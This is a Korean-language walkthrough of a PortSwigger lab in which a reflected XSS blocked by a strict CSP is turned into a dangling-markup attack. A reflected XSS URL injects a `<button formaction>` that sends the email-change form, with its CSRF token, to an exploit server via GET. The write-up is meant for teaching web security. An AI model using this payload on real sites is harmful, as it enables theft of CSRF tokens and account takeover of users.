# 매우 엄격한 CSP로 보호된 Reflected XSS: dangling markup 공격

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

매우 엄격한 CSP라 스크립트 실행 불가. dangling markup으로 CSRF 토큰을 유출.

## 풀이

이메일 변경에 반사 XSS가 있지만 매우 엄격한 CSP가 스크립트를 막는다. 다만 CSP에 `form-action`이 없어, dangling-markup으로 `<button formaction>`을 주입해 CSRF 토큰이 담긴 폼 제출을 공격자 서버로 가로챈다.

1. 이메일 변경 입력의 클라이언트 검증은 DevTools로 input `type`을 email→text로 바꿔 우회한다. 폼에 CSRF 토큰 hidden input이 있음을 확인.
2. `email` 쿼리 파라미터로 반사 XSS를 트리거하되, 유효 이메일 형식 뒤에 `">`로 닫고 버튼을 주입한다(CSP에 `form-action`이 없어 formaction 리다이렉트가 허용됨):

```
https://YOUR-LAB-ID.web-security-academy.net/my-account?email=foo@bar"><button formaction="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit">Click me</button>
```

3. POST로는 토큰이 body에 있어 URL에 안 보인다. 그래서 폼 메서드를 **GET**으로 바꾸도록 주입하면, 제출 시 CSRF 토큰이 쿼리스트링으로 노출된다.
4. 익스플로잇 서버에서 피해자가 이 버튼을 누르게(또는 자동 제출) 유도해, 접근 로그에서 CSRF 토큰을 캡처한다. 이 토큰으로 이메일 변경 CSRF를 완성한다.

## 포인트

- CSP에 `form-action`이 없으면 dangling-markup `<button formaction>`으로 폼 제출을 외부로 보낼 수 있다.
- GET 폼으로 바꾸면 CSRF 토큰이 URL로 노출돼 캡처 가능 — 스크립트 없이 토큰을 탈취.
